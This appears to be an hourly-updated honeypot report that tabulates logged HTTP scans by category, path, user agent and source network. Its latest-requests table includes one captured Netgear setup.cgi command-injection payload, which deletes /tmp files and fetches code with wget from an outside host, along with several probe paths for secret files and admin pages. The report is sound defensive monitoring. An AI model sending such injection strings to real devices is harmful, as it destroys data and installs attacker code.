Live data from [http-honeypot](https://github.com/eduardoklein/http-honeypot), updated every hour.
Source addresses are cut to their network. Request bodies and headers are not listed.

# Honeypot report

Requests: 950. Unreadable lines: 0.

## Bait chain

Networks that requested `/.env`: 3. Networks that sent the bait password: 0 (none).

## Latest requests

| Time (UTC) | Network | Method | Path | Category |
|---|---|---|---|---|
| 2027-01-01T18:51:27 | 77.239.124.0/24 | `GET` | `/tmui/login.jsp` | Other scan |
| 2027-01-01T18:47:58 | 205.210.31.0/24 | `GET` | `/` | Self-identified scanner |
| 2027-01-01T18:36:00 | 89.248.172.0/24 | `` | `????o???k??RH??#?:N????/??T???y?h?????="??? ??,??n?Y?bhl?(=':???o????????????(?` | TLS on the HTTP port |
| 2027-01-01T17:41:13 | 198.74.56.0/24 | `GET` | `/` | Home page visit |
| 2027-01-01T17:41:04 | 45.79.207.0/24 | `GET` | `/` | Self-identified scanner |
| 2027-01-01T16:38:00 | 66.228.40.0/24 | `GET` | `/` | Home page visit |
| 2027-01-01T16:36:19 | 198.235.24.0/24 | `GET` | `/` | Self-identified scanner |
| 2027-01-01T16:36:02 | 45.79.163.0/24 | `` | `????u???q???????O?}?JKa????H??O??3??]=g??;?????/?+???????????` | TLS on the HTTP port |
| 2027-01-01T16:24:54 | 180.149.126.0/24 | `GET` | `/stalker_portal/server/tools/auth_simple.php` | Other scan |
| 2027-01-01T16:09:15 | 190.2.145.0/24 | `GET` | `/admin/config.php` | CMS or admin probe |
| 2027-01-01T15:59:27 | 156.226.168.0/24 | `CONNECT` | `www.cloudflare.com:443` | Open proxy check |
| 2027-01-01T15:40:38 | 16.145.208.0/24 | `GET` | `/api/v1/version` | Product fingerprinting |
| 2027-01-01T15:40:38 | 16.145.208.0/24 | `GET` | `/@vite/client` | Product fingerprinting |
| 2027-01-01T15:34:48 | 172.236.119.0/24 | `GET` | `/` | Home page visit |
| 2027-01-01T15:34:19 | 45.33.12.0/24 | `` | `????u???q???*??%???moj?I{r??[?[???x?&j??4??????/?+???????????` | TLS on the HTTP port |
| 2027-01-01T15:18:52 | 176.32.193.0/24 | `` | `????o???k??RH??#?:N????/??T???y?h?????="??? ??,??n?Y?bhl?(=':???o????????????(?` | TLS on the HTTP port |
| 2027-01-01T15:17:48 | 115.50.175.0/24 | `GET` | `/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=rm+-rf+/tmp/*;wget+http://115.5` | Command injection |
| 2027-01-01T14:58:14 | 170.64.154.0/24 | `GET` | `/` | Self-identified scanner |
| 2027-01-01T14:35:35 | 172.236.228.0/24 | `GET` | `/` | Home page visit |
| 2027-01-01T14:32:58 | 188.166.1.0/24 | `GET` | `/favicon.ico` | Home page visit |

## Attack categories

| Category (ATT&CK) | Requests |
|---|---|
| Secret hunting (T1552.001) | 210 |
| Home page visit (T1595) | 182 |
| Other scan (T1595) | 166 |
| Self-identified scanner (T1595) | 79 |
| CMS or admin probe (T1595.003) | 73 |
| Command injection (T1190) | 68 |
| Product fingerprinting (T1595.002) | 62 |
| TLS on the HTTP port (T1595) | 52 |
| Other protocol probe (T1595) | 33 |
| MCP server probe (T1595.003) | 12 |
| RDP probe (T1595) | 6 |
| Open proxy check (T1090) | 4 |
| Path traversal (T1190) | 2 |
| Login attempt (T1110) | 1 |

## Top paths

| Path | Requests |
|---|---|
| `/` | 211 |
| `/favicon.ico` | 35 |
| `/boaform/adminformLogout//boaform/admin/login.asp` | 24 |
| `/api/v1/version` | 11 |
| `/@vite/client` | 10 |
| `/.env` | 8 |
| `/admin/config.php` | 7 |
| `/Bin/ScreenConnect.ClientSetup.msi?e=Access&y=Guest` | 6 |
| `????` | 6 |
| `PRI * HTTP/2.0` | 5 |
| `/cgi-bin/luci/;stok=/locale?form=country` | 4 |
| `/robots.txt` | 4 |
| `/api/mcp` | 3 |
| `/mcp/` | 3 |
| `/mcp` | 3 |

## Top user agents

| User agent | Requests |
|---|---|
| `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko)` | 419 |
| `-` | 123 |
| `Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/12` | 79 |
| `Mozilla/5.0` | 54 |
| `Mozilla/5.0 (Macintosh; Intel Mac OS X 13_1) AppleWebKit/537.36 (KHTML, like Gec` | 49 |
| `Mozilla/5.0 zgrab/0.x` | 31 |
| `Mozilla/5.0 (compatible; Infrawatch/1.0; +https://infrawat.ch/)` | 23 |
| `Mozilla/5.0 (compatible; GenomeCrawlerd/1.0; +https://www.nokia.com/genomecrawle` | 14 |
| `Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126` | 12 |
| `Go-http-client/1.1` | 11 |
| `xfa1` | 11 |
| `Hello from Palo Alto Networks, find out more about our scans in https://docs-cor` | 10 |
| `Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/15` | 10 |
| `Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)` | 10 |
| `Mozilla/5.0 (compatible; AssetCollector/0.1)` | 10 |

## Top source networks

| Network | Requests |
|---|---|
| 130.12.182.0/24 | 382 |
| 185.242.3.0/24 | 77 |
| 134.122.66.0/24 | 36 |
| 216.180.246.0/24 | 16 |
| 172.236.228.0/24 | 14 |
| 47.242.74.0/24 | 10 |
| 190.2.145.0/24 | 10 |
| 149.245.192.0/24 | 9 |
| 2.26.172.0/24 | 8 |
| 106.75.65.0/24 | 8 |
| 64.205.72.0/24 | 7 |
| 2.57.17.0/24 | 7 |
| 103.170.40.0/24 | 7 |
| 172.104.11.0/24 | 7 |
| 65.49.1.0/24 | 7 |

## Requests per day

| Day | Requests |
|---|---|
| 2026-12-31 | 652 |
| 2027-01-01 | 226 |
| 2026-12-30 | 72 |

